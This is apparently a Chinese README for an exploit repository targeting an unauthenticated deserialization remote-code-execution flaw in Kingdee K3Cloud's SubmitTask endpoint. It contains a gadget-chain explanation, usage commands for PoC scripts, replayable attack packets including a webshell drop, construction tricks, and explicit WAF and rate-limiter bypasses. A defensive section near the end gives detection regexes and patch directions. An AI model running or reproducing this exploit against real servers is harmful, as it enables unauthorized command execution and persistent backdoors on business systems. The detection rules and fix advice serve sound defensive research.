# 金蝶云星空 K3Cloud SubmitTask 反序列化远程代码执行漏洞

> **Kingdee K3Cloud `BackAppService.SubmitTask` Unauthenticated Deserialization RCE**
>
> 实测版本：K3Cloud **9.0.553.10**（产品线 "9.1"）｜K3Cloud **6.2.321.9**（另一利用面）
> 漏洞类型：CWE-502（不可信数据反序列化）
> 认证要求：**无需认证**
> 利用形态：单请求命令执行 / 请求头传参命令执行 / 单请求命令回显

---

## 0x00 概述

K3Cloud 服务框架层暴露的 `Kingdee.BOS.ServiceFacade.ServicesStub.Computing.BackAppService.SubmitTask.common.kdsvc` 端点，在反序列化 `task` 参数时存在一条由多个框架特性叠加形成的类型混淆链。

**程序中没有任何一行代码"接收并执行命令"**——RCE 由四个各自合法的框架特性组合而成（gadget chain）：

| 零件 | 正常用途 | 单独看有问题吗 |
|---|---|---|
| `___InstClassType__` 类型提示 | 客户端传派生类（多态序列化） | 无——问题仅在 `Type.GetType` **无程序集白名单** |
| `ObjectDataProvider` | WPF 绑定时延迟调用方法取数（通用方法调用器） | 无——UI 框架标配 |
| `KDTypeJsonConverter` | 业务类 Type 属性的 JSON 往返 | 无——**默认注册**于 reader converter 列表 |
| 赋值即 `Refresh()` | UI 尽快出数据（响应式设计） | 无——不知道调用者是谁 |

**漏洞 = 不可信输入 × 类型选择权 × 通用方法调用器 × 即时触发。**

```
攻击者 JSON ──→ ___InstClassType__ 提示 ──→ Type.GetType（无白名单）──→ 实例化任意类型
                                    │
                    ResultInfo`1[[System.Windows.Data.ObjectDataProvider]]
                                    │
              Result 属性按 ODP 填充: ObjectType ← KDTypeJsonConverter(string→Type)
                                    │
              ObjectDataProvider.set_ObjectType ──→ Refresh()（赋值即触发）
                                    │
              InvokeMember 反射调用 ──→ Process.Start("cmd.exe", "/c ...")  ← RCE
```

命令执行发生在**参数反序列化阶段**——早于业务方法调用。业务方法随后的强转失败（`ResultInfo`1[ObjectDataProvider] 无法转换为 ComputeTask`）不影响已完成的执行，该强转错误即为**成功回显签名**。

完整反编译代码级分析见 **[analysis/K3Cloud-SubmitTask-反序列化RCE-原理分析.md](analysis/K3Cloud-SubmitTask-反序列化RCE-原理分析.md)**。

---

## 0x01 影响版本

| 版本 | 类型提示 | 本漏洞利用面 | 备注 |
|---|---|---|---|
| 6.2.321.9 | ❌ 不存在 | `format=Binary` → `BinaryFormatterProxy`（无 binder，无需 gadget） | 已实测复现 |
| **9.0.553.10** | ✅ `___InstClassType__`（三下划线） | **本仓库全部 PoC** | 已实测复现（默认配置） |
| 其他 9.x 补丁级别 | 键名拼法可能为两下划线 `__InstClassType__` | 同机理 | 按目标实测调整键名 |

---

## 0x02 仓库结构

```
k3cloud-submittask-rce/
├── README.md
├── analysis/
│   └── K3Cloud-SubmitTask-反序列化RCE-原理分析.md      # 反编译代码逐段分析
├── poc/
│   ├── poc_k3cloud_91_hdr.py      # ★ 推荐：请求头驱动命令 + 单请求回显
│   ├── poc_k3cloud_91_echo.py     # 命令硬编码 XAML + KD_E1_CMD 回显
│   └── poc_k3cloud_91.py          # 直填 ODP（最短 payload，两步回显）
└── packets/
    ├── packet_hdr_rce.txt         # ★ 请求头驱动完整原始数据包（可直接重放）
    ├── packet_echo_full.txt       # 硬编码命令 + 回显数据包
    ├── packet_rce_direct.txt      # 直填 ODP 数据包（804 字节）
    ├── packet_stage1_rce_drop.txt # RCE 投放 webshell（攻击全生命周期演示）
    └── packet_stage2_backdoor_echo.txt # webshell 裸 Cmd 头回显
```

---

## 0x03 使用方法

### 请求头驱动版（推荐）

```bash
python poc/poc_k3cloud_91_hdr.py "whoami"
python poc/poc_k3cloud_91_hdr.py "tasklist /SVC"
python poc/poc_k3cloud_91_hdr.py "ipconfig /all"
```

命令通过 `Cmd` 请求头传入，body 为可复用静态模板，**单请求内回显**：

```
HTTP 200 | 命令: whoami
==== 回显 ====
nt authority\network service
```

链路（动态值全程不进入方法参数位）：

```
① HttpRequest.SaveAs(path, True)      静态参数，把整个请求（含 Cmd 头）存盘
② Process.Start("cmd.exe", "for /f ... findstr /b Cmd: ... do %b > out")
                                       写死的提取命令从文件抠出头值并执行
③ WaitForExit
④ Response.WriteFile(out)             静态参数，输出写进同一请求的响应体
```

### 直填 ODP 版（最稳、零 WAF 特征）

```bash
python poc/poc_k3cloud_91.py http://127.0.0.1 "tasklist /SVC"
```

### 原始数据包重放

修改 `packets/packet_hdr_rce.txt` 中的 `Host` 与 `Cmd` 头后直接重放。

---

## 0x04 关键构造细节（实测踩坑，复现必读）

| # | 细节 | 原因 |
|---|---|---|
| 1 | hint 键为 **三下划线** `___InstClassType__` | 9.1 拼法；写错静默忽略，task 按声明类型处理 |
| 2 | `ObjectType` 必须使用**完整程序集限定名**（含 Version/PublicKeyToken） | `KDTypeJsonConverter` 内 `Type.GetType(短名)` 返回 null 且不抛异常 → ODP 缺 ObjectType → 静默不执行 |
| 3 | XAML 中**所有元素名必须带前缀**（`<lc:ObjectDataProvider>`） | WAF 拦截规则匹配"无前缀 XML 标签+带引号属性"（`<\w+ \w+="`）；冒号前缀使正则失效。流通 PoC 的 `xmlns:lc=` 全前缀写法即为此 |
| 4 | `Cmd` 请求头保持干净（无 `> & \` 等元字符） | 含元字符的头触发请求静默阉割（gadget 不执行且无报错）；复杂命令用 `powershell -NoP -Enc <base64>` |
| 5 | JSON 属性顺序 `MethodParameters → MethodName → ObjectType` | 每个赋值都触发一次 Refresh，ObjectType 最后赋值时参数全部就位 |
| 6 | ODP 布尔参数须用 `<sys:Boolean>` 而非字符串 | `InvokeMember` 默认 binder 不做 string→bool 转换，字符串参数直接找不到方法（静默） |
| 7 | 落盘输出路径选 `C:\Windows\Temp`、`C:\Users\Public`、`WebSite\UploadFiles` | NETWORK SERVICE（应用池身份）可写；用户桌面/Program Files 拒绝 |

---

## 0x05 成功判定

响应为固定强转错误即为**执行成功签名**：

```
response_error:...
错误信息: 类型"Kingdee.BOS.BusinessEntity.ResultInfo`1[System.Windows.Data.ObjectDataProvider]"
          的对象无法转换为类型"Kingdee.BOS.Computing.ComputeTask"
```

（gadget 已在反序列化阶段执行完毕，强转错误是事后才抛的）

---

## 0x06 防御体系实测（9.0.553.10）

| 防线 | 实测行为 | 绕过 |
|---|---|---|
| WAF：XML 标签+引号属性模式 | 拦截含无前缀 XML 标签的 body（响应"参数错误,当前请求已经被拦截规则阻止"） | **全前缀元素名**（`<lc:...>`） |
| 攻击计数器 | 重复利用形态请求进入长窗口拦截 | 等待 / 重启（iisreset + Guard 服务） |
| `format=Binary` 路径 | `403 N002` 内容级拦截（6.2 无此拦截） | 无（9.1 已封死） |
| 请求头元字符 | 含 shell 元字符的头 → gadget 静默失效 | 头保持干净 / powershell -Enc |

---

## 0x07 检测建议（蓝队）

```sql
-- 规则1（零误报）: 类型提示引用非金蝶程序集
body 匹配 /"___InstClassType__"\s*:\s*"[^"]*(PresentationFramework|System\.Windows|System\.Diagnostics|mscorlib)/

-- 规则2（结构指纹）: ODP 属性三件套 + kdsvc
body 同时含 "ObjectType" AND "MethodName" AND "MethodParameters" AND URL 以 .kdsvc 结尾

-- 规则3（成功确认，高危）: RCE 已执行
response 含 "ObjectDataProvider" 且含 "无法转换为类型\"Kingdee.BOS.Computing.ComputeTask\""

-- 规则4: 直填 ODP 形态（无 XAML 特征）
body 含 "System.Diagnostics.Process" 完整 AQN 且含 "___InstClassType__"
```

合法流量中 `___InstClassType__` 的值恒以 `, Kingdee.` 结尾（写侧 `GetInstTypeAsmStr` 决定）——系统程序集出现在提示值中为零概率事件。

修复方向：`GetInstType` / `SetPropertyValue` 的类型解析加程序集白名单（仅允许金蝶业务实体）；`KDTypeJsonConverter` 拒绝系统命名空间；SubmitTask 类接口补充登录校验；监控 `UploadFiles\*.aspx` 等可写目录。

---

## 0x08 免责声明

本仓库内容仅用于**授权安全研究与企业自有资产的漏洞验证**。使用者应遵守所在地法律法规，未经授权对他人系统进行测试属违法行为，由此产生的一切后果与作者无关。

---

## 0x09 致谢

- 感谢流通 PoC 提供的原始数据包形态（`___InstClassType__` + 全前缀 XAML + `Cmd` 头设计）
- 反编译分析基于 ilspycmd，分析环境为 K3Cloud 9.0.553.10 原厂安装
